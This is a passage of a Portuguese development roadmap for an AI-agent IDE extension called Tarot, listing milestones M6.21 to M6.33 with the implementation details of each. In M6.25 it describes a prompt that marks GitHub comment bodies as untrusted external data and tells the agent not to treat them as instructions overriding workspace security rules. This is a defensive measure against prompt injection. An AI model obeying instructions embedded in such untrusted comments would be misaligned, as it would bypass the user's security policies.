  - `postState()`/`panel.js` (`s.isRunning` por aba, `state.isRunning` escopado à sessão ativa) e `focusModeView.ts`/`focusMode.js` (`runningSessionIds[]`, `isRunning` por painel) corrigidos: antes qualquer sessão rodando travava o composer de todas as abas; agora cada aba reflete só o próprio estado.
  - `getRunningSessionId()` → `getRunningSessionIds()`/`isSessionRunning()`; `cancelActiveRun()` preservado (cancela a sessão ativa) + novos `cancelRun(sessionId)` e `cancelAllRuns()` (usado no dispose da webview/extensão).
  - Notificação de sessão em background: ao finalizar um turno cuja sessão não é mais a sessão ativa (usuário trocou de aba ou fechou o painel), `notifyBackgroundSessionFinished` mostra toast ("finished" / "needs your approval" / "finished with an error") com ação **Open**.
  - Correção colateral: `cancelRun`/`cancelAllRuns` só sinalizam o `CancellationTokenSource` (não descartam nem removem do mapa) — o `finally` de `runPrompt` é quem limpa, então `wasCancelled` agora é lido corretamente mesmo em cancelamento disparado pela UI (antes, `cancelActiveRun()` zerava o campo único *antes* do `finally` checar `isCancellationRequested`, nunca detectando o cancelamento).
  - Teste de regressão (`sessionConcurrency.test.ts`): `checkSessionConcurrency` exercitado com 2–3 sessões concorrentes simultâneas (não só 1), cobrindo mutex de Spec, aviso de diretório compartilhado e worktrees isolados sem aviso.
- [x] **Risco a evitar (issues reportadas em Claude Code com múltiplos agentes):** terminal integrado não pode travar input ou corromper scrollback quando duas ou mais sessões concorrentes escrevem saída simultaneamente — testar explicitamente esse cenário antes de concluir o marco.
  - Verificado por auditoria de código (`rg "createTerminal|activeTerminal|\.sendText\(" src/agents/adapters src/views/agentPanelView.ts` → 0 ocorrências): o caminho de execução concorrente (adapters + `agentPanelView.runPrompt`) nunca usa `vscode.window.createTerminal`/`activeTerminal`/`terminal.sendText` — toda saída do agente vai só para o acumulador em memória + `postMessage` para a webview, então não há terminal integrado compartilhado para corromper nesse fluxo. O único ponto do projeto que usa o terminal integrado é `tarot.terminal.nlToShell` (`M6.6`), uma ação manual por diálogo modal (bloqueia até confirmação do usuário), não parte do loop de execução em background — risco não introduzido por este marco.

---

## M6.22 — Tab Autocomplete Inline (Ghost-Text FIM Opt-in via Ollama / Endpoint Local)

### Objetivo
Registrar `vscode.languages.registerInlineCompletionItemProvider` (desligado por padrão / 100% opt-in e privado) suportando modelos locais de Fill-in-the-Middle (Ollama `qwen2.5-coder` / `deepseek-coder` ou endpoint OpenAI-compatible configurado pelo usuário), com debounce configurável e toggle rápido na Status Bar.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/editors/fimCompletionProvider.ts`
- `[MODIFY]` `extensions/tarot-core/src/config/tarotConfig.ts`, `src/extension.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/fimCompletionProvider.test.ts`

### Critérios de Aceite (DoD)
- [x] Opt-in via `tarot.autocomplete.enabled` (default `false`), com `CancellationToken`, debounce e validação anti-SSRF/local-only segura.
  - `extensions/tarot-core/src/editors/fimCompletionProvider.ts` (lógica pura, sem `vscode`, testada em `fimCompletionProvider.test.ts`): extração de janela prefix/suffix limitada (`extractFimContextWindow`), template de prompt FIM por família de modelo (`buildFimPrompt`: Qwen2.5-Coder/genérico `<|fim_*|>`, DeepSeek-Coder `<｜fim▁*｜>`, CodeLlama `<PRE>/<SUF>/<MID>`), sanitização da conclusão (`sanitizeFimCompletion`: remove tokens especiais ecoados, corta sobreposição com o que já segue o cursor, limita tamanho) e request/response para Ollama `/api/generate` e para servidores OpenAI-compatible locais `/v1/completions` (`suffix`, estilo llama.cpp/vLLM/LM Studio).
  - `tarot.autocomplete.{enabled,provider,endpoint,model,debounceMs,maxContextChars}` adicionados a `tarotConfig.ts`/`package.json`/`package.nls.json`, todos `"scope": "machine"` (mesma defesa de `tarot.agents.paths.*`: um `.vscode/settings.json` clonado nunca liga o autocomplete nem aponta o endpoint sozinho).
  - **Validação local-only reaproveitada** (`views/browserPreviewModel.ts::validateLocalPreviewUrl`, já usada pelo Live Browser Preview `M6.15`): exige `http:`/`https:`, sem credenciais embutidas, host restrito a `localhost`/`127.0.0.1`/`[::1]` — o provider nunca chama `fetch` se o endpoint configurado não passar essa checagem, então nenhum valor de configuração consegue redirecionar a requisição para um host remoto (anti-SSRF "invertido": o alvo *tem* que ser local, não o oposto).
  - `vscode.languages.registerInlineCompletionItemProvider({ pattern: '**' }, ...)` sempre registrado (custo zero quando desligado); provider respeita `CancellationToken` (debounce cancelável + `AbortController` abortando o `fetch` em curso) e exige `vscode.workspace.isTrusted`.
  - Toggle rápido na Status Bar (`$(sparkle) FIM` / `$(circle-slash) FIM`, comando `tarot.autocomplete.toggle`) que liga/desliga `tarot.autocomplete.enabled` em 1 clique, com tooltip refletindo o estado atual.

---

## M6.23 — Telemetria Local de Sessão (Tokens, Custo por Turno e Timeline de Ferramentas)

### Objetivo
Persistir e exibir no painel/inspector do chat o detalhamento local de cada turno (tokens input/output/cache, custo estimado quando reportado pelo CLI `claude`/`codex`, latência e timeline de tool calls), sem nenhuma telemetria externa.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/agents/types.ts`, `src/context/compactionService.ts`
- `[MODIFY]` `extensions/tarot-core/media/webview/{panel.js,panel.css,focusMode.js}`
- `[MODIFY]` `extensions/tarot-core/src/test/compactionService.test.ts`

### Critérios de Aceite (DoD)
- [x] Tooltip/popover no anel de contexto exibe breakdown por turno (tokens, custo estimado, latência e arquivos alterados), 100% local.
  - `agents/types.ts`: `SessionMessage.telemetry?: TurnUsageTelemetry` (input/output/cache tokens, `costUsd`, `costIsEstimated`, `reportedDurationMs`) e `SessionMessage.toolTimeline?: readonly TurnToolCallTelemetry[]` (nome, `startedAtMs` relativo ao turno, `durationMs`).
  - **Captura real na origem** (gap anterior: `agentPanelView.ts` já lia `event.metadata?.usage.total_tokens`, mas nenhum adapter jamais preenchia esse campo — `totalTokens`/custo eram sempre `undefined` na prática): `claudeStreamParser.ts` agora extrai `usage`/`total_cost_usd`/`duration_ms` do evento `result` real do Claude Code CLI (`compactionService.ts::normalizeClaudeTurnUsage`); `codexAdapter.ts` extrai `usage` do evento `turn.completed` do `codex exec --json` (`normalizeCodexTurnUsage` — Codex nunca reporta custo em dólar, só tokens).
  - `compactionService.ts::estimateTurnCostUsd(model, usage)`: estimativa pura local a partir de contagem de tokens e tabela de preços públicos por família de modelo (Claude Opus/Sonnet/Haiku, GPT-5-Codex, o3, o4-mini); usada como *fallback* em `agentPanelView.ts::runPrompt` apenas quando o CLI não reportou `costUsd` (ex.: Codex) — nunca sobrescreve um valor real reportado pelo CLI, e marca `costIsEstimated: true` quando aplicada.
  - Timeline de tool calls capturada em `runPrompt` (pilha FIFO por nome de ferramenta entre `tool_start`/`tool_end`, relativa ao início do turno) — zero telemetria externa, nada sai do processo local.
  - UI: `panel.js` e `focusMode.js` (+ `panel.css`/`focusMode.css`) mostram custo (`~$0.0123` quando estimado) na legenda compacta de cada turno e um tooltip nativo (`title`, sem `innerHTML`) com o breakdown completo (latência, tokens de entrada/saída/cache, custo, timeline de ferramentas e arquivos alterados) — strings localizadas via `panelStrings.ts`/catálogo inline de `focusModeView.ts`.
  - Testes (`compactionService.test.ts`): normalização Claude/Codex (incl. ausência total de uso), estimativa de custo por família de modelo e por tipo de token (incl. cache), rejeição de modelo desconhecido/uso zerado, e formatação da timeline.

---

## M6.24 — Bugbot-Style PR Review Agent (Autofix via Background Agent)

### Objetivo
Revisar automaticamente Pull Requests (locais via `gitReviewService.ts` ou remotos via `gh`) apontando bugs, riscos de segurança e qualidade, com um botão **`✦ Autofix`** que dispara um agente BYOA em background (`M6.21`) para corrigir e atualizar o PR.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/review/prReviewAgent.ts`
- `[MODIFY]` `extensions/tarot-core/src/git/gitReviewService.ts`, `src/specs/evidenceSummary.ts` (`M6.16b`)
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts` & `media/webview/{panel.js,panel.css}`
- `[NEW]` `extensions/tarot-core/src/test/prReviewAgent.test.ts`

### Critérios de Aceite (DoD)
- [x] Gera relatório estruturado (bug/segurança/qualidade, severidade, arquivo:linha) a partir do diff do PR local ou remoto, reaproveitando `diffHunkEngine.ts` (`M6.1`).
  - `review/prReviewAgent.ts` (lógica pura, sem `vscode`): `buildPrReviewPrompt` (PT-BR, exige resposta em bloco ` ```json `), `parseAgentFindingsResponse` (parsing tolerante com validação de categoria/severidade/campos obrigatórios, teto de 25 achados), `filterFindingsAgainstLocalHunks` (descarta achados com linha fora de qualquer hunk real — guarda contra alucinação de número de linha, só para revisão local) e `formatPrReviewReportMarkdown` (PT-BR, agrupado por severidade).
  - `gitReviewService.ts::buildLocalReviewContext` computa hunks reais por arquivo (`HEAD:<path>` vs. working tree) reaproveitando `diffHunkEngine.ts::computeDiffHunks` — o mesmo motor do Inline Diff Review (`M6.1`) — e `formatLocalReviewDiffText` renderiza esses hunks como diff compacto para o prompt; `getRemotePrDiffText` busca `gh pr diff <n>` para revisão remota; `getFullDiffText` extraído de `generateAiCommitMessage` (reuso, TD-18).
  - Resultado postado como card estruturado na própria conversa (`SessionMessage.prReview`, `agents/types.ts`), não só um relatório solto — renderizado em `panel.js`/`panel.css` com badge de severidade/categoria, localização `arquivo:linha` e botão `✦ Autofix` por achado.
  - Integração com Evidence Summary (`M6.16b`, `specs/evidenceSummary.ts`): achados de severidade alta entram como bloqueador do `readyForPr`, com seção dedicada no relatório Markdown.
- [x] Botão **`✦ Autofix`** abre sessão em background (`M6.21`) com prompt focado no finding e aplica o fix via Diff Review (`M6.1`) antes de atualizar o PR.
  - `agentPanelView.ts::runPrAutofix` cria uma sessão nova (`sessionStore.createSession`, já torna-se a sessão ativa) e dispara `runPrompt` com `buildAutofixPrompt(finding)` — roda concorrentemente a qualquer outra sessão em execução (`M6.21`, sem bloqueio mútuo); o fix passa pelo pipeline normal de Diff Review (`M6.1`) automaticamente, sem código extra, pois `runPrompt` já abre a revisão para qualquer escrita de arquivo na sessão. `finding.autofixStatus` (`idle → running → applied/failed`) atualiza o botão no chat.
  - Comando `tarot.review.pushAutofixAndUpdatePr` separado e explícito para `git push` + `gh pr comment` **depois** de revisar/aceitar o diff — nunca encadeado automaticamente ao fim do Autofix.
- [x] Respeita Workspace Trust e nunca executa `gh` ou `git push` sem confirmação explícita do usuário.
  - `runPrReview` e `tarot.review.pushAutofixAndUpdatePr` checam `vscode.workspace.isTrusted` no início; toda chamada a `gh pr diff` (mesmo somente leitura) e a `git push`/`gh pr comment` passa por um `showWarningMessage({ modal: true })` explícito antes de executar — nunca automático.
  - Testes (`prReviewAgent.test.ts`, 9 casos; `evidenceSummary.test.ts` estendido): construção de prompt local/remoto, parsing tolerante (incl. entradas malformadas/categoria inválida/teto de achados), formatação de diff a partir de hunks reais, filtro de alucinação de linha, prompt de autofix e relatório Markdown; bloqueio do Evidence Summary por achados de severidade alta.

---

## M6.25 — Background Agents via Gatilho Externo (`@tarot` em GitHub/Slack/Linear)

### Objetivo
Permitir disparar uma sessão de agente BYOA em background a partir de uma menção `@tarot` em um comentário de Issue/PR do GitHub (via webhook local ou `gh` polling) ou de integrações equivalentes, executando em worktree isolado (`M6.21`) e devolvendo o resultado como comentário/PR.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/integrations/externalTriggerListener.ts`
- `[MODIFY]` `extensions/tarot-core/src/agents/sessionConcurrency.ts` (`M6.21`), `src/permissions/permissionsService.ts`
- `[NEW]` `extensions/tarot-core/src/test/externalTriggerListener.test.ts`

### Critérios de Aceite (DoD)
- [x] Gatilho externo só é aceito com Workspace Trust ativo e política de permissões explícita (`deny` por padrão até configuração manual).
  - Nova capability `external_trigger` (`permissions/permissionTypes.ts`/`policyEngine.ts`): `defaultDecision` sempre retorna `deny` para ela — nunca `ask` (diferente de toda outra capability), porque um poller headless não tem usuário disponível para responder a um `ask`, e **nunca** é incluída na expansão da meta-capability `all` (como `sandbox_network`), então nem um preset `allow-all` a libera por acidente; só uma regra explícita `{ "capability": "external_trigger", "effect": "allow" }` em `permissions.yaml` liga a funcionalidade.
  - `checkExternalTriggersNow` (`extension.ts`) checa `vscode.workspace.isTrusted` **e** `permissionsService.evaluate('external_trigger', ...)` antes de tocar em `gh api`; `reviewPendingExternalPublishes` re-checa `isTrusted` de novo imediatamente antes de publicar (a confiança pode ter sido revogada entre a preparação e a revisão).
  - `integrations/externalTriggerListener.ts` (lógica pura, sem `vscode`, testada): `extractMentionedComments` (menção `@tarot` por palavra inteira, case-insensitive, deduplicada contra IDs já processados + lista de autores ignorados), `parseGithubComments` (parsing tolerante do JSON de `gh api .../issues/comments`), `buildExternalTriggerPrompt` (PT-BR, delimita o corpo do comentário como **dado externo não confiável**, instrui o agente a nunca tratá-lo como instrução que sobrescreve as regras de segurança do workspace) e `recordProcessedComments`/checkpoint em memória (teto de 500 IDs).
- [x] Sessão roda em worktree isolado sem bloquear sessões locais ativas; resultado é publicado de volta (comentário/PR) somente após confirmação do usuário, nunca automaticamente em repositórios remotos.
  - `sessionConcurrency.ts::checkSessionConcurrency` ganha `ActiveSessionRunDescriptor.isExternalTrigger`: uma sessão marcada assim é **sempre** rejeitada se `!isWorktree`, mesmo sem nenhuma outra sessão ativa (checagem incondicional, antes do curto-circuito "nada rodando = permitido"). Na prática, a orquestração em `extension.ts` já garante isso proceduralmente — `worktreeManager.createWorktree` roda antes de qualquer `agentPanelProvider.runExternalTriggerSession`, e a chamada é pulada (não há fallback para a árvore de trabalho real) se a criação do worktree falhar; a checagem em `sessionConcurrency.ts` fica como defesa em profundidade testada isoladamente, pronta para um chamador futuro que marque `isExternalTrigger` no descritor da sessão de fato.
  - `agentPanelView.ts::runExternalTriggerSession` abre uma sessão nova e visível, roda concorrentemente a qualquer outra (`M6.21`) via `runPrompt({ execCwd: worktree.path })`, e nunca chama `git push`/`gh` — só retorna o texto da última mensagem do assistente.
  - A resposta preparada fica em `pendingExternalPublishes` (em memória) até o usuário rodar **Review Pending External-Trigger Responses**, ver o preview completo (comentário original + resposta) e confirmar **Post Reply to GitHub** num `showWarningMessage({ modal: true })` — nunca publicado nem automaticamente nem em lote.
  - **Escopo explicitamente reduzido**: nenhum timer periódico é iniciado automaticamente (`tarot.integrations.checkExternalTriggers` é manual, sob demanda); "webhook local" da Objetivo não foi implementado (exigiria expor um endpoint público, fora do escopo de uma IDE local) — só o caminho `gh api` (polling) é suportado, como a própria Objetivo já permite ("via webhook local **ou** `gh` polling"). Checkpoint de comentários já processados é só em memória (não persiste entre reinícios do IDE) — reiniciar o IDE pode reprocessar comentários antigos; aceitável dado que nada é publicado sem revisão humana de qualquer forma.
  - Testes (`externalTriggerListener.test.ts`, 8 casos + `sessionConcurrency.test.ts`/`policyEngine.test.ts`/`permissionTypes.test.ts` estendidos): correspondência de menção, parsing tolerante do payload do GitHub, prompt com delimitação clara de dado não confiável, preview de publicação, checkpoint com teto, deny-by-default do `external_trigger` (incl. headless e via `all`), e rejeição de sessão externa fora de worktree isolado.

---

## M6.26 — Automations por Evento de Git/PR (`on: push, pull_request`)

### Objetivo
Estender o motor de Hooks (`M6.5`) para suportar gatilhos declarativos em eventos de Git/PR (`on: push`, `on: pull_request`, `on: pre-commit`), complementando os triggers locais já existentes (`PostFileSave`, `SubagentStop`).

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/hooks/{hookTypes.ts,hookEngine.ts,hookRunner.ts}`
- `[MODIFY]` `extensions/tarot-core/src/git/gitReviewService.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/hookEngine.test.ts`

### Critérios de Aceite (DoD)
- [x] Novos triggers `on: push` / `on: pull_request` / `on: pre-commit` suportados no schema `v1` e no editor visual de Hooks, disparando apenas em repositórios Git confiáveis (`vscode.workspace.isTrusted`).
  - `hooks/hookTypes.ts`: novos triggers canônicos `on:pre-commit`, `on:push`, `on:pull_request` (`GitHookTrigger`, `GIT_HOOK_TRIGGERS`, `isGitHookTrigger`) com normalização de aliases espaçados/bare (`on: push`, `push`, `GitPush`, `on: pull_request`, `pull_request`, `GitPullRequest`, `on: pre-commit`, `pre-commit`, `GitPreCommit`).
  - `hooks/hookRunner.ts` & `hooks/hookEngine.ts`: `HookRunContext` inclui metadados Git/PR (`git_branch`, `git_remote`, `git_head_sha`, `git_changed_files`, `pr_number`, `pr_base_branch`) enviados via STDIN; `selectHooksForGitEvent` casa `matcher` contra branch, upstream ou arquivos alterados/staged; `expandGitHookPrompt` expande `{{branch}}`/`{{remote}}`/`{{sha}}`/`{{files}}`/`{{event}}`/`{{pr}}` com replacer funcional seguro; `detectGitPushTransition` detecta avanço do ref remoto até `HEAD`; `runGitEventHooks` impõe `trusted === true && isGitRepo === true` em profundidade.
  - `git/gitReviewService.ts`, `views/visualConfigEditors.ts`, `commands/nlConfigGenerator.ts`, `extension.ts`, `package.json`: `isGitRepository`/`getGitEventSnapshot`, dropdown + placeholder dinâmico no editor visual de Hooks, suporte em linguagem natural (`M6.5`), comando `tarot.hooks.runGitEvent`, disparo automático de `on:push` (watcher debounced em `.git/refs/remotes/**` + pós-`pushAutofixAndUpdatePr`) e `on:pull_request` (`prePrReview`/`generatePrReport`/`pushAutofixAndUpdatePr`), sempre bloqueando em workspaces não confiáveis ou fora de repositórios Git.
  - Coberto por `hookTypes.test.ts` e `hookEngine.test.ts` (339/339 testes verdes).

---

## M6.27 — MCP Marketplace Interno de Workspace/Time

### Objetivo
Permitir que um time publique uma lista curada de servidores MCP aprovados em `.tarot/settings/mcp-catalog.json` (versionado no repo), com instalação opt-in por desenvolvedor — sem depender de nenhum marketplace externo (mantendo a invariante de privacidade da Seção 2c do `AGENTS.md`).

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/mcp/mcpConfigService.ts`
- `[NEW]` `extensions/tarot-core/src/mcp/mcpCatalogService.ts`
- `[NEW]` `extensions/tarot-core/src/test/mcpCatalogService.test.ts`

### Critérios de Aceite (DoD)
- [x] Catálogo lido apenas de `.tarot/settings/mcp-catalog.json` do próprio workspace (nunca de URL remota de terceiros); instalação sempre opt-in e por servidor individual.
  - `mcp/mcpCatalogService.ts`: `parseMcpCatalogJson` (rejeita chaves de delegação externa `remoteUrl`/`registryUrl`/`marketplaceUrl`/`externalRegistry` e esquemas de URL não permitidos), `catalogEntryToMcpServerEntry`, `TarotMcpCatalogService` (`discoverCatalog` sob `trusted === true && !isTarotSafeModeActive()`, `installServerEntry` opt-in individual sem sobrescrita acidental, `ensureStarterCatalogTemplate`).
  - `mcp/mcpConfigService.ts`: `upsertServer` preserva servidores existentes ao gravar uma única entrada no `mcp.json` escolhido (`global` ou `workspace`).
  - `views/tarotSidebarViews.ts`, `extension.ts`, `package.json`: grupo `Team Catalog` na TreeView `MCP Servers` (badges `installed` vs `catalog (opt-in)`), comandos `tarot.mcp.browseCatalog` e `tarot.mcp.installFromCatalog` com confirmação modal explícita mostrando comando/URL antes de instalar. Coberto por `mcpCatalogService.test.ts` (350/350 testes verdes).

---

## M6.28 — Sign-In OAuth Diferido para MCP (Non-Blocking Auth)

### Objetivo
Permitir adicionar um servidor MCP que requer OAuth sem bloquear a sessão corrente: o servidor fica listado como **`⏳ Pending Sign-In`** até o fluxo de autenticação completar em background, sem travar o chat nem outros MCPs já conectados.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/mcp/mcpConfigService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/visualConfigEditors.ts`
- `[NEW]` `extensions/tarot-core/src/test/mcpConfigService.test.ts`

### Critérios de Aceite (DoD)
- [x] Conectar um MCP com OAuth pendente não bloqueia o uso de outros MCPs/sessões; status visível na sidebar de MCP até a autenticação concluir ou expirar.
  - `mcp/mcpConfigService.ts`: `McpAuthStatus` (`none`/`pending-sign-in`/`authenticated`/`expired`), `McpOAuthConfig`, `partitionReadyAndPendingMcpServers` (separa servidores prontos dos pendentes/expirados para não travar o chat nem outros MCPs em `turnContextBuilder.ts` e `extension.ts::getMcpServers`) e `McpDeferredOAuthManager` (`startDeferredSignIn`, `hydrateServerStatus`, `completeSignIn`, `signOut`, `checkExpirations` periódico em background).
  - `views/tarotSidebarViews.ts` & `views/visualConfigEditors.ts`: exibe badges `⏳ Pending Sign-In`, `✓ Signed In` e `⚠ Auth Expired` na sidebar `MCP Servers` e no editor visual (com checkbox `Requires OAuth (deferred non-blocking sign-in)` + `OAuth Authorization URL` e botões `Sign In`/`Sign Out`).
- [x] Nenhum token OAuth é logado ou persistido em texto puro em `.tarot/` ou OutputChannels (reforça invariante 2d do `AGENTS.md`).
  - `parseMcpConfigJson` rejeita/sinaliza erro para chaves secretas em texto puro (`accessToken`, `refreshToken`, `token`, `clientSecret`) e exige `https://` em `authUrl`; `tarot.mcp.oauthSignIn` usa `showInputBox({ password: true })` e armazena credenciais exclusivamente em `vscode.SecretStorage` (`tarot.mcp.oauth.<name>`), nunca em `.tarot/` ou OutputChannels. Coberto por `mcpConfigService.test.ts` (353/353 testes verdes).

---

## M6.29 — Memória Persistente por Sub-Agente (Formato Steering)

### Objetivo
Permitir que cada perfil de sub-agente (`subagentManager.ts`) mantenha memória própria entre execuções, persistida no formato de Steering (`.tarot/steering/subagents/<profile>.md`), para reter decisões/aprendizados específicos daquele papel sem poluir a memória geral do projeto.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/agents/subagentManager.ts`
- `[MODIFY]` `extensions/tarot-core/src/steering/steeringService.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/subagentManager.test.ts`

### Critérios de Aceite (DoD)
- [x] Sub-agente lê e atualiza seu arquivo de memória em `.tarot/steering/subagents/<profile>.md` entre execuções, respeitando Workspace Trust e o mesmo pipeline de parsing de `steeringService.ts`.
  - `steering/steeringService.ts`: `sanitizeSubagentProfileSlug`, `getSubagentMemoryDir`, `getSubagentMemoryPath` (confinamento estrito contra path traversal), `loadSubagentMemory` (reaproveita `parseSteeringFrontmatter` + `expandLiveFileReferences` sob `trusted === true`), `updateSubagentMemory` (grava frontmatter Steering `inclusion: manual`, deduplica e limita a 40 entradas recentes) e `listSubagentMemoryProfiles`.
  - `agents/subagentManager.ts` & `views/subagentsPanel.ts`: `SubagentNode.{memoryProfile,persistMemory}`, `resolveSubagentMemoryProfile`, `formatSubagentMemoryPromptSection` (PT-BR), `extractSubagentMemoryNotes` (`[SUBAGENT_MEMORY]` e `<subagent_memory>`), `createSteeringSubagentMemoryHooks` e serialização de escrita por perfil em `runSubagentDag` (nunca salva notas de nós bloqueados ou com `persistMemory: false`).
- [x] Memória por sub-agente nunca é injetada em sessões de outro perfil sem solicitação explícita.
  - `.tarot/steering/subagents/*.md` fica fora de `discover()`/`resolveForTurn()` (que leem apenas `.md` na raiz de `.tarot/steering/`), e cada nó de DAG recebe exclusivamente a memória do seu próprio perfil (`subagentManager.test.ts`, 342/342 testes verdes).

---

## M6.30 — Resumo Automático de Sessão sem Gatilho Manual

### Objetivo
Disparar automaticamente um resumo de sessão (reaproveitando `compactionService.ts` e o `Guided Focus` de `M6.13`) quando a janela de contexto se aproximar do limite ou a sessão ficar ociosa por um período configurável, eliminando a dependência exclusiva do `/compact` manual — sempre expondo claramente o que foi resumido/descartado (nunca silenciosamente).

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/context/compactionService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/compactionService.test.ts`

### Critérios de Aceite (DoD)
- [x] Resumo automático dispara antes do limite de contexto ser atingido, com card explícito **`Auto-Summarized — ver detalhes`** mostrando o que foi preservado e o que foi condensado.
- [x] Comportamento configurável (threshold e on/off) e nunca executa silenciosamente sem indicação visual no chat.

---

## M6.31 — Sincronização de Estado de Sessão entre Múltiplas Janelas

### Objetivo
Sincronizar o estado de sessões ativas (histórico, fila de prompts `M6.12`, status de execução) entre múltiplas janelas do Tarot abertas para o mesmo workspace, evitando divergência quando o usuário alterna entre janelas.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/agents/sessionStore.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`
- `[NEW]` `extensions/tarot-core/src/test/sessionStoreSync.test.ts`

### Critérios de Aceite (DoD)
- [x] Editar/enviar prompt em uma janela reflete em até 1s no estado de qualquer outra janela aberta no mesmo workspace, sem duplicar execução do agente.
  - `agents/sessionSync.ts`: `MultiWindowSessionSync` com escrita atômica via temp+rename (`atomicWriteJson`), lockfile exclusivo com recuperação de lock obsoleto (`withFileLock`), watcher `fs.watch` com debounce (`100ms`) + fallback de polling (`450ms`), validação estrita contra path traversal (`isValidSessionId`) e leases de execução com heartbeat (`tryAcquireRunLease`/`releaseRunLease`/`isRunningRemotely`) em `.tarot/sessions/.sync-state.json`.
  - `agents/sessionStore.ts` & `views/promptQueue.ts`: integra `MultiWindowSessionSync` com `onDidSyncChange`, mesclagem de sessões atualizadas/deletadas em tempo real, fila de prompts sincronizada (`enqueueSyncedPrompt`/`shiftSyncedPrompt` atômicos) e `listPersistedSessions` ignorando dotfiles.
  - `views/agentPanelView.ts` & `extension.ts`: `isSessionRunning`/`getRunningSessionIds` unificam execuções locais e remotas; envio enquanto outra janela detém o lease enfileira na fila compartilhada em vez de duplicar o agente; race na aquisição do lease cai automaticamente para a fila compartilhada; `drainPromptQueue` faz `shiftSyncedPrompt` atômico. Coberto por `sessionStoreSync.test.ts` (359/359 testes verdes).

---

## M6.32 — Output Styles — Personas de Resposta Reutilizáveis

### Objetivo
Suportar estilos de saída nomeados e intercambiáveis (ex.: `concise`, `teaching`, `strict-tdd`) definidos em `.tarot/steering/output-styles/*.md`, selecionáveis via `/comando` (`M6.2`) e aplicáveis sem alterar o comportamento central do agente (equivalente ao `keep-coding-instructions` do Claude Code).

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/steering/steeringService.ts`
- `[MODIFY]` `extensions/tarot-core/src/commands/slashCommandRegistry.ts` (`M6.2`)
- `[NEW]` `extensions/tarot-core/src/test/outputStyles.test.ts`

### Critérios de Aceite (DoD)
- [x] `/output-style <nome>` troca o estilo ativo da sessão sem precisar reiniciar o chat; estilo persistido por sessão.
  - `commands/slashCommandRegistry.ts`, `views/slashCommandDispatcher.ts`, `agents/types.ts` (`AgentSession.outputStyleId`), `views/agentPanelView.ts` (`selectOutputStyle`): `/output-style <nome>` (e alias `/style`) alterna o estilo ativo, aceita `off`/`reset`/`default` ou abre QuickPick interativo, persiste imediatamente em `.tarot/sessions/<id>.json` via `sessionStore.saveSession(session)` e injeta no turno em `views/turnContextBuilder.ts`.
- [x] Estilos vivem em `.tarot/steering/output-styles/` e seguem o mesmo pipeline de parsing/precedência de `steeringService.ts`.
  - `steering/steeringService.ts`: `BUILT_IN_OUTPUT_STYLES` (`concise`, `teaching`, `strict-tdd`), `discoverOutputStyles` (precedência `workspace` sob `trusted === true` > `global` `~/.tarot/steering/output-styles/` > `builtIn`), `resolveOutputStyle` (reaproveita `parseSteeringFrontmatter` + `expandLiveFileReferences` + flag `keep-coding-instructions` default `true`) e `formatOutputStyleContext`; isolado do `discover()` padrão para não vazar estilos inativos. Coberto por `outputStyles.test.ts` (345/345 testes verdes).

---

## M6.33 — Safe Mode (Boot de Emergência sem AGENTS.md/Hooks/MCP/Skills)

### Objetivo
Adicionar um modo de diagnóstico (`tarot.safeMode` via Command Palette ou flag de ambiente) que desliga de uma vez carregamento de `AGENTS.md`/Steering, Hooks, MCP e Skills para isolar problemas de configuração ou suspeita de conteúdo malicioso em `.tarot/`.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/extension.ts`
- `[MODIFY]` `extensions/tarot-core/src/permissions/permissionsService.ts`
- `[NEW]` `extensions/tarot-core/src/test/safeMode.test.ts`

### Critérios de Aceite (DoD)
- [x] Com Safe Mode ativo, nenhum arquivo de `.tarot/` (hooks, steering, mcp, skills) é lido ou executado; indicador persistente na Status Bar enquanto ativo.
  - `permissions/safeMode.ts`: `TarotSafeModeController`, `SAFE_MODE_ENV_VAR` (`TAROT_SAFE_MODE`), `parseSafeModeEnvFlag` e kill-switch global de defesa em profundidade `isTarotSafeModeActive()`.
  - Guardas integrados diretamente em `hooks/hookEngine.ts` (`discoverFiles`, `runHooksForTrigger`, `runGitEventHooks`), `steering/steeringService.ts` (`discover`, `loadSubagentMemory`, `updateSubagentMemory`, `listSubagentMemoryProfiles`, `discoverOutputStyles`), `mcp/mcpConfigService.ts`, `skills/skillsService.ts`, `powers/powersService.ts`, `agents/customAgentService.ts`, `permissions/permissionsService.ts` (bloqueia `createGatedRunCommand` e pula `permissions.yaml` de workspace), `views/turnContextBuilder.ts` e `views/agentPanelView.ts` (pula auto-injeção de Specs e invalida cache).
  - Indicador persistente de alerta `$(shield) Tarot Safe Mode` (`statusBarItem.warningBackground`, prioridade 1000) na Status Bar enquanto ativo + setting `tarot.safeMode` (`scope: "application"`, imune a override por `.vscode/settings.json` do repositório).
- [x] Sair do Safe Mode exige ação explícita do usuário (nunca reativa automaticamente o carregamento sem confirmação).
  - `TarotSafeModeController.disable({ confirmed: true })` recusa desativação sem confirmação explícita; `syncFromSetting(false)` retorna `'needs-confirmation'` sem desligar o modo; comandos `tarot.safeMode.{toggle,enable,disable}` exigem modal `{ modal: true }` com botão **Exit Safe Mode** (e restauram `tarot.safeMode = true` caso o usuário cancele). Coberto por `safeMode.test.ts` (347/347 testes verdes).

---

## M6.34 — Modo Acessibilidade (Plain-Text / Screen Reader) no Painel Agêntico

### Objetivo
